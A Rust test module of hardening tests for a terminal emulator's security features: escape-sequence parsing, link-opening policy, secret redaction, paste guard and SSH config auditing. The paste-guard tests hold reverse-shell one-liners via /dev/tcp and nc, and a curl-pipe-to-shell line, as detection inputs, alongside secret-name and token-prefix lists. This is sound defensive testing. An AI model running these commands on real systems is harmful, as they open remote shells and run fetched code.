//! Proof/depth round 28: hostile/false-ready seams rounds
//! 2-27 left behind, from the proof27 owed candidates
//! (osc8 live-group eviction, scrollback/history/snippets/
//! restore/keybindings bounds, decode_ps1 raw controls,
//! unbounded lowercase, fish escaping, SGR 51/52 + 5/6,
//! ScanReport coverage, IME/charset forged state, link
//! labels/punctuation/token params, secret-marker alignment,
//! OAuth code=, drop/ssh/mux/search/loopback, paste reverse
//! shells, remaining derived-Debug content). Seeded tests
//! first, verified failing on the proof-27 tree, then fixed
//! fail-closed. Chief-calls are listed in the commit body.
//! Secret-shaped fixtures are built at runtime from parts,
//! never committed as literals.

#[cfg(test)]
mod tests {
    fn secret() -> String {
        ["correct", "horse", "battery"].concat()
    }

    #[test]
    fn proof28_input_charset96_designation_consumed() {
        use crate::input::ModeTracker;
        // ESC - . / designate 96-char sets; the final byte
        // was treated as ground, so a following ESC sequence
        // that is really the charset final's successor in a
        // hostile stream surfaced as a mode/OSC event.
        assert!(ModeTracker::new().feed(b"\x1b-\x1b[?1000h").is_empty());
        assert!(ModeTracker::new()
            .feed(b"\x1b.\x1b]52;c;eQ==\x07")
            .is_empty());
        assert!(ModeTracker::new().feed(b"\x1b/\x1b[?1000h").is_empty());
        // A real designation then a real mode still reports.
        assert_eq!(ModeTracker::new().feed(b"\x1b-B\x1b[?1000h").len(), 1);
    }

    #[test]
    fn proof28_sgr_encircled_and_rapid_blink_distinct() {
        use crate::color_quantize::ColorDepth;
        use crate::sgr_state::{encode_full, parse_params, Attrs};
        // 51 framed vs 52 encircled, 5 slow vs 6 rapid
        // blink were conflated; round-trip changed rendition.
        assert_ne!(parse_params("51"), parse_params("52"));
        assert_ne!(parse_params("5"), parse_params("6"));
        let mut a = Attrs::default();
        a.apply_params("52").unwrap();
        assert_eq!(encode_full(a, ColorDepth::Truecolor), "52");
        let mut b = Attrs::default();
        b.apply_params("6").unwrap();
        assert_eq!(encode_full(b, ColorDepth::Truecolor), "6");
        // 54 clears both frame forms, 25 both blink forms.
        let mut c = Attrs::default();
        c.apply_params("52;54").unwrap();
        assert_eq!(encode_full(c, ColorDepth::Truecolor), "");
        let mut d = Attrs::default();
        d.apply_params("6;25").unwrap();
        assert_eq!(encode_full(d, ColorDepth::Truecolor), "");
    }

    #[test]
    fn proof28_vt_scanreport_coverage_forged_benign() {
        use crate::vt::{Risk, ScanReport};
        // Sequences not covering bytes_scanned laundered
        // unscanned bytes into Benign.
        let r = ScanReport {
            sequences: vec![],
            truncated_input: false,
            bytes_scanned: 100,
        };
        assert_eq!(r.max_risk(), Risk::Malformed);
        assert!(r.has_sensitive());
        let empty = ScanReport {
            sequences: vec![],
            truncated_input: false,
            bytes_scanned: 0,
        };
        assert_eq!(empty.max_risk(), Risk::Benign);
    }

    #[test]
    fn proof28_ime_digits_forged_page_size() {
        use crate::ime_plan::{CandidateList, LabelStyle};
        // validate() refuses Digits page > 10, but pub
        // fields + eff clamp 26 showed unlabelled slots.
        let l = CandidateList {
            items: (0..30).map(|i| i.to_string()).collect(),
            selected: 0,
            page_size: 26,
            labels: LabelStyle::Digits,
        };
        assert!(l.page_items().len() <= 10);
        assert!(l
            .page_items()
            .iter()
            .all(|(_, label, _, _)| !label.is_empty()));
    }

    #[test]
    fn proof28_charset_gr_zero_forged() {
        use crate::charset::{Charset, CharsetState};
        // GR is documented 1..=3; forged gr=0 invoked the
        // 94-char G0 set into GR instead of falling back.
        let mut s = CharsetState::new();
        s.g[0] = Charset::DecSpecial;
        s.gr = 0;
        assert_eq!(s.translate(0xe1), Some('á'));
    }

    #[test]
    fn proof28_links_bare_host_port_labels() {
        use crate::links::find_links;
        for line in [
            "example..com:8443/x",
            "-example.com:8443/x",
            ".example.com:8443/x",
            "example-.com:8443/x",
        ] {
            assert!(find_links(line).is_empty(), "linked {line}");
        }
        let long = format!("{}.com:8443/x", "a".repeat(64));
        assert!(find_links(&long).is_empty(), "linked oversized label");
        assert!(!find_links("example.com:8443/x").is_empty());
    }

    #[test]
    fn proof28_link_visible_host_punctuation() {
        use crate::link_policy::{plan_link_open, visible_text_host, Verdict};
        // Wrapping/trailing punctuation skipped the OSC 8
        // visible-host lie check entirely.
        for text in [
            "(bank.example)",
            "[bank.example]",
            "\"bank.example\"",
            "bank.example,",
            "bank.example#login",
        ] {
            assert_eq!(
                visible_text_host(text),
                Some("bank.example".to_string()),
                "{text}"
            );
            assert_ne!(
                plan_link_open("https://evil.example/", text).verdict,
                Verdict::Open,
                "{text}"
            );
        }
    }

    #[test]
    fn proof28_osc8_id_forged_params_cap() {
        use crate::links::Osc8;
        // parse_osc8 caps params at 1024; forged params
        // were scanned whole by id().
        let o = Osc8 {
            params: format!("{}:id=x", "a".repeat(2000)),
            uri: "https://e.example/".into(),
        };
        assert_eq!(o.id(), None);
    }

    #[test]
    fn proof28_osc8_live_group_survives_zero_width_flood() {
        use crate::osc8_registry::{Osc8Registry, MAX_EXPLICIT_GROUPS};
        // FIFO eviction dropped a live-span mapping while
        // retaining dead zero-width flood mappings.
        let mut reg = Osc8Registry::new();
        reg.open("id=victim", "https://example.com/", 0, 0);
        reg.close(0, 5);
        for i in 0..=MAX_EXPLICIT_GROUPS {
            reg.open(&format!("id=n{i}"), "https://example.com/", 0, 0);
            reg.close(0, 0);
        }
        reg.open("id=victim", "https://example.com/", 1, 0);
        reg.close(1, 5);
        assert_eq!(reg.group_at(0, 0).map(|g| g.len()), Some(2));
    }

    #[test]
    fn proof28_history_summary_forged_counts() {
        use crate::history_file::{summary, HistoryEntry, HistoryReport, MAX_ENTRIES};
        let e = HistoryEntry {
            command: "ls".into(),
            started_at: None,
            elapsed_secs: None,
            paths: vec![],
            truncated: false,
        };
        let report = HistoryReport {
            entries: vec![e; MAX_ENTRIES + 1],
            malformed: usize::MAX,
            ..Default::default()
        };
        let s = summary(&report);
        assert!(!s.contains(&usize::MAX.to_string()), "{s}");
        assert!(!s.contains(&(MAX_ENTRIES + 1).to_string()), "{s}");
    }

    #[test]
    fn proof28_plan_restore_forged_cwd_cap() {
        use crate::persistence::{ChromeTheme, SessionState, TabState, MAX_CWD_BYTES};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::{plan_restore, RestoreFacts, TabAction};
        use std::collections::BTreeSet;
        use std::path::PathBuf;
        let huge = PathBuf::from(format!("/{}", "a".repeat(100_000)));
        let tabs: Vec<TabState> = (0..4)
            .map(|_| TabState {
                profile: ProfileKind::Bash,
                cwd: huge.clone(),
                title: String::new(),
                custom_title: false,
            })
            .collect();
        let state = SessionState {
            tabs,
            active: 0,
            split: None,
            font_size: 13.0,
            theme: ChromeTheme::Dark,
            cursor_blink: true,
            notifications: true,
        };
        let mut facts = RestoreFacts::new(PathBuf::from("/tmp"));
        facts.existing_dirs = BTreeSet::from([huge, PathBuf::from("/tmp")]);
        let plan = plan_restore(&state, &facts).unwrap();
        for tab in &plan.tabs {
            let cwd = match &tab.action {
                TabAction::SpawnNow { cwd }
                | TabAction::SpawnNowFallback { cwd }
                | TabAction::Defer { cwd, .. } => Some(cwd),
                TabAction::Skip { .. } => None,
            };
            if let Some(cwd) = cwd {
                assert!(
                    cwd.as_os_str().len() <= MAX_CWD_BYTES,
                    "planned cwd {} bytes",
                    cwd.as_os_str().len()
                );
            }
        }
    }

    #[test]
    fn proof28_keybindings_apply_overrides_cap() {
        use crate::keybindings::{apply_overrides, Action, Binding, Chord, Key, Modifiers};
        let binding = Binding {
            action: Action::NewTab,
            chord: Chord::new(Modifiers::CTRL, Key::Char('t')),
        };
        let base = vec![binding; 100_000];
        assert!(apply_overrides(&base, &[], &[]).len() <= 8192);
    }

    #[test]
    fn proof28_prompt_decode_ps1_raw_controls() {
        use crate::prompt_theme::{decode_ps1, PromptContext, RenderOptions};
        // Raw ESC/BEL/bidi in the literal PS1 passed
        // through unsanitised (context fields are sanitised).
        let ctx = PromptContext::default();
        let (out, _notes) = decode_ps1(
            "\u{1b}]52;c;AAAA\u{7}\u{202e}x\\u",
            &ctx,
            &RenderOptions::default(),
        );
        assert!(!out.contains('\u{1b}'), "{out:?}");
        assert!(!out.contains('\u{7}'), "{out:?}");
        assert!(!out.contains('\u{202e}'), "{out:?}");
    }

    #[test]
    fn proof28_unbounded_lowercase_precheck() {
        use crate::history_file::HistoryFormat;
        use crate::mux_layout::Preset;
        use crate::profile_import::detect_format;
        use crate::profiles::ProfileKind;
        use crate::terminfo::fallback_chain;
        // Whole-input lowercase before any length check:
        // a megabyte name copied per call.
        let huge = "x".repeat(1 << 20);
        let started = std::time::Instant::now();
        for _ in 0..500 {
            assert!(ProfileKind::parse(&huge).is_none());
            assert!(Preset::from_name(&huge).is_none());
            assert!(HistoryFormat::parse(&huge).is_none());
            assert!(!fallback_chain(&huge).is_empty());
            assert!(detect_format(&huge, "").is_none());
        }
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "lowercase precheck took {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn proof28_history_fish_escaped_path_representable() {
        use crate::history_file::{export_plan, parse, serialise, HistoryEntry, HistoryFormat};
        // Escaped fish path exceeded the line cap and
        // reparsed as malformed, yet export claimed no loss.
        let e = HistoryEntry {
            command: "ls".into(),
            started_at: None,
            elapsed_secs: None,
            paths: vec!["\\".repeat(40_000)],
            truncated: false,
        };
        let plan = export_plan(std::slice::from_ref(&e), HistoryFormat::Fish);
        let reparsed = parse(
            serialise(std::slice::from_ref(&e), HistoryFormat::Fish).as_bytes(),
            Some(HistoryFormat::Fish),
        );
        let round_trips = reparsed
            .entries
            .first()
            .map(|r| r.paths == e.paths)
            .unwrap_or(false);
        assert!(
            round_trips || plan.entries == 0 || plan.paths_lost > 0,
            "false-ready export: {plan:?}"
        );
    }

    #[test]
    fn proof28_scrollback_plan_query_work() {
        use crate::scrollback_index::{QueryPlan, ScrollbackIndex};
        // plan_query materialised every trigram's postings
        // into sets before the rarest/common check.
        let line: String = (0..400u32)
            .map(|i| char::from_u32(0x4e00 + i).unwrap())
            .collect();
        let mut idx = ScrollbackIndex::new();
        for _ in 0..20_000 {
            idx.append_line(&line);
        }
        let started = std::time::Instant::now();
        let plan = idx.plan_query(&line);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "plan_query took {:?}",
            started.elapsed()
        );
        match plan {
            QueryPlan::Candidates(ids) => assert_eq!(ids.len(), 20_000),
            QueryPlan::ScanAll { reason } => panic!("scan-all: {reason}"),
        }
    }

    #[test]
    fn proof28_snippets_bounds_precheck() {
        use crate::snippets::{expand, Snippet};
        // Megabyte tag/value copied and scanned whole
        // before the caps refused them.
        let huge = "x".repeat(1 << 20);
        let started = std::time::Instant::now();
        for _ in 0..2000 {
            assert!(Snippet::new("x", "${v}")
                .unwrap()
                .with_tags(&[huge.as_str()])
                .is_err());
            let s = Snippet::new("x", "${v}").unwrap();
            assert!(expand(&s, &[("v", huge.as_str())], None).is_err());
        }
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "snippet bounds took {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn proof28_command_secret_markers_aligned() {
        use crate::command_analytics::contains_secret_marker;
        let s = secret();
        for name in [
            "DB_PASS",
            "MYSQL_PWD",
            "AUTH",
            "SESSION",
            "SENTRY_DSN",
            "SIGNINGKEY",
            "AUTHKEY",
            "MASTERKEY",
            "WEBHOOK_URL",
            "MNEMONIC",
        ] {
            assert!(contains_secret_marker(&format!("run {name}={s}")), "{name}");
        }
        let tok = ["gh", "p_"].concat() + &"A".repeat(36);
        assert!(contains_secret_marker(&format!("echo {tok}")));
        assert!(contains_secret_marker(&format!(
            "git clone https://{s}@example.com/x"
        )));
    }

    #[test]
    fn proof28_redact_env_secret_names_aligned() {
        let s = secret();
        for name in [
            "AUTHKEY",
            "SESSIONKEY",
            "WEBHOOK_URL",
            "MNEMONIC",
            "SALT",
            "OTP",
        ] {
            assert!(
                crate::redact::redact(&format!("{name}={s}")).total() > 0,
                "redact {name}"
            );
        }
        for name in ["SIGNINGKEY", "SIG"] {
            assert!(crate::env_model::name_looks_secret(name), "env {name}");
        }
        // Lookalikes stay clean.
        assert!(!crate::env_model::name_looks_secret("MONKEY"));
        assert_eq!(crate::redact::redact("MONKEY=banana").total(), 0);
    }

    #[test]
    fn proof28_provider_prefixes_aligned() {
        for p in ["ASIA", "xapp-", "ya29.", "xoxe-"] {
            let v = p.to_string() + &"A".repeat(24);
            assert!(crate::env_model::value_looks_secret(&v), "env {p}");
            assert!(
                crate::redact::redact(&format!("value {v}")).total() > 0,
                "redact {p}"
            );
        }
    }

    #[test]
    fn proof28_oauth_code_parameter() {
        let s = secret();
        let url = format!("https://example.com/cb?code={s}");
        assert!(crate::env_model::value_looks_secret(&url));
        assert!(crate::env_model::value_looks_secret(&format!(
            "https://example.com/cb#code={s}"
        )));
        assert!(crate::env_model::name_looks_secret("CODE_VERIFIER"));
        assert!(crate::redact::redact(&url).total() > 0);
        assert!(crate::command_analytics::contains_secret_marker(&format!(
            "curl {url}"
        )));
        // Bare code= (exit/status) is not flagged.
        assert!(!crate::env_model::name_looks_secret("CODE"));
    }

    #[test]
    fn proof28_drop_warnings_examined_cap() {
        use crate::drop_quote::{
            DropKind, DropPlan, DropWarning, PlannedItem, ShellDialect, MAX_DROP_ITEMS,
        };
        // Forged plan: warning only past the item cap was
        // still surfaced by an unbounded scan.
        let item = |warnings: Vec<DropWarning>| PlannedItem {
            kind: DropKind::Path,
            value: "x".into(),
            quoted: "'x'".into(),
            warnings,
        };
        let mut items: Vec<PlannedItem> = (0..MAX_DROP_ITEMS).map(|_| item(vec![])).collect();
        items.push(item(vec![DropWarning::NonAscii]));
        let plan = DropPlan {
            dialect: ShellDialect::Posix,
            items,
            refused: vec![],
            refused_dropped: 0,
            text: String::new(),
        };
        assert!(plan.warnings().is_empty(), "{:?}", plan.warnings());
    }

    #[test]
    fn proof28_ssh_x11_trusted_masking() {
        use crate::ssh_config::{audit, EffectiveHost};
        use std::collections::BTreeMap;
        let eff = |pairs: &[(&str, &str)]| EffectiveHost {
            alias: "h".into(),
            hostname: "h.example".into(),
            user: String::new(),
            port: 22,
            identity_files: vec![],
            certificate_files: vec![],
            forwards: vec![],
            proxy_jump: None,
            proxy_command: None,
            local_command: None,
            remote_command: None,
            strict_host_key_checking: None,
            forward_agent: None,
            extras: pairs
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect::<BTreeMap<_, _>>(),
            matched_block_lines: vec![],
            warnings: vec![],
        };
        // ForwardX11 yes + Trusted no: forwarding risk was
        // masked by the trusted key's mere presence.
        let risks = audit(&eff(&[("forwardx11", "yes"), ("forwardx11trusted", "no")]));
        assert!(
            risks.iter().any(|r| r.code == "x11-forwarding"),
            "{risks:?}"
        );
        // Trusted alone does not enable forwarding: inert.
        let risks = audit(&eff(&[("forwardx11trusted", "yes")]));
        assert!(
            !risks.iter().any(|r| r.code.starts_with("x11")),
            "{risks:?}"
        );
        // Both yes: trusted risk.
        let risks = audit(&eff(&[("forwardx11", "yes"), ("forwardx11trusted", "yes")]));
        assert!(risks.iter().any(|r| r.code == "x11-trusted"), "{risks:?}");
    }

    #[test]
    fn proof28_mux_split_cross_axis_minimum() {
        use crate::mux_layout::{split_pane, Dir, Node, Rect};
        // Split checked only the split axis; a 1-row pane
        // split horizontally into 1-row slivers.
        let mut root = Node::Leaf {
            id: 1,
            rect: Rect::new(10, 1, 0, 0),
        };
        assert!(split_pane(&mut root, 1, Dir::Horizontal, 2, 50).is_err());
        let mut root = Node::Leaf {
            id: 1,
            rect: Rect::new(1, 10, 0, 0),
        };
        assert!(split_pane(&mut root, 1, Dir::Vertical, 2, 50).is_err());
    }

    #[test]
    fn proof28_search_highlight_span_end_cap() {
        use crate::search::{highlight_spans, match_at, SearchMatch, MAX_LINE_CHARS};
        let m = [SearchMatch {
            line: 0,
            col: MAX_LINE_CHARS,
            len: MAX_LINE_CHARS,
        }];
        assert!(highlight_spans(&m, None)
            .iter()
            .all(|s| s.end <= MAX_LINE_CHARS && s.end > s.start));
        assert_eq!(
            match_at(
                &[SearchMatch {
                    line: 0,
                    col: 0,
                    len: usize::MAX
                }],
                0,
                MAX_LINE_CHARS + 1
            ),
            None
        );
    }

    #[test]
    fn proof28_loopback_range() {
        use crate::remote_session::RemoteTarget;
        use crate::shell_integration::host_is_local;
        for h in ["127.0.0.2", "0:0:0:0:0:0:0:1", "[::ffff:7f00:1]"] {
            assert!(host_is_local(Some(h), Some("myhost")), "{h}");
        }
        assert!(!host_is_local(
            Some("127.0.0.1.evil.example"),
            Some("myhost")
        ));
        let t = RemoteTarget {
            user: None,
            host: "127.0.0.2".into(),
            port: None,
        };
        assert!(t.is_loopback());
    }

    #[test]
    fn proof28_paste_reverse_shell() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        for text in [
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n",
            "nc -e /bin/sh 192.0.2.1 4444\n",
        ] {
            assert_eq!(analyze_paste(text, false).risk, PasteRisk::Danger, "{text}");
        }
    }

    #[test]
    fn proof28_paste_attached_interpreter_and_shell_expansion() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        for text in [
            "ruby -e'puts 1'\n",
            "node --eval=console.log(1)\n",
            "curl https://example.invalid/x | ${SHELL:-sh}\n",
        ] {
            assert_eq!(analyze_paste(text, false).risk, PasteRisk::Danger, "{text}");
        }
    }

    #[test]
    fn proof28_link_token_first_parameter() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // First query parameter never matched the token
        // name list (leading ?/# included in the split).
        let s = secret();
        for uri in [
            format!("https://example.com/cb?code={s}"),
            "https://example.com/cb?bearer=abc123".to_string(),
            "https://example.com/cb#sessionid=abc123".to_string(),
        ] {
            let p = plan_link_open(&uri, "");
            assert!(
                p.risks.contains(&Risk::TokenLikeParameter),
                "{uri}: {:?}",
                p.risks
            );
            assert_ne!(p.verdict, Verdict::Open, "{uri}");
        }
    }

    #[test]
    fn proof28_link_executable_and_sensitive_targets() {
        use crate::link_policy::{plan_link_open, Verdict};
        for uri in [
            "https://example.com/setup.exe",
            "file:///tmp/x.terminal",
            "file:///tmp/x.dotm",
            "file:///home/u/.ssh/id_rsa",
        ] {
            assert_ne!(plan_link_open(uri, "").verdict, Verdict::Open, "{uri}");
        }
    }

    #[test]
    fn proof28_debug_no_user_content_cast_archive_index() {
        use crate::bookmarks::BookmarkSet;
        use crate::font_fallback::FontFace;
        use crate::history_analytics::ProgramStats;
        use crate::recording::{CastEvent, CastHeader, EventKind, ParsedCast};
        use crate::scrollback_codec::Archive;
        use crate::scrollback_index::ScrollbackIndex;
        use crate::snippets::PaletteHit;
        use crate::workspace_restore::RestoreFacts;
        // Derived Debug printed recording output, indexed
        // tokens, bookmark labels, paths and names whole.
        let marker = "user-content-marker";
        let cast = ParsedCast {
            header: CastHeader {
                width: 80,
                height: 24,
                timestamp: None,
                title: marker.into(),
                command: marker.into(),
                env: vec![("K".into(), marker.into())],
            },
            events: vec![CastEvent {
                time_ms: 0,
                kind: EventKind::Output,
                data: marker.into(),
            }],
            skipped_events: 0,
            truncated: false,
            dropped_events: 0,
            pending_bytes: 0,
            pending_clipboard_drop: false,
        };
        assert!(!format!("{cast:?}").contains(marker), "ParsedCast");
        let archive = Archive::from_lines(&[marker]);
        assert!(!format!("{archive:?}").contains(marker), "Archive");
        let mut idx = ScrollbackIndex::new();
        idx.append_line(marker);
        assert!(!format!("{idx:?}").contains(marker), "ScrollbackIndex");
        let mut marks = BookmarkSet::new();
        marks.set(0, marker);
        assert!(!format!("{marks:?}").contains(marker), "BookmarkSet");
        let facts = RestoreFacts::new(marker.into());
        assert!(!format!("{facts:?}").contains(marker), "RestoreFacts");
        let face = FontFace::new(marker, vec![(0x20, 0x7e)], false, false);
        assert!(!format!("{face:?}").contains(marker), "FontFace");
        let hit = PaletteHit {
            name: marker.into(),
            score: 1,
            frecency: 1.0,
        };
        assert!(!format!("{hit:?}").contains(marker), "PaletteHit");
        let stats = ProgramStats {
            program: marker.into(),
            count: 1,
            failures: 0,
            total_duration_ms: 1,
        };
        assert!(!format!("{stats:?}").contains(marker), "ProgramStats");
    }
}
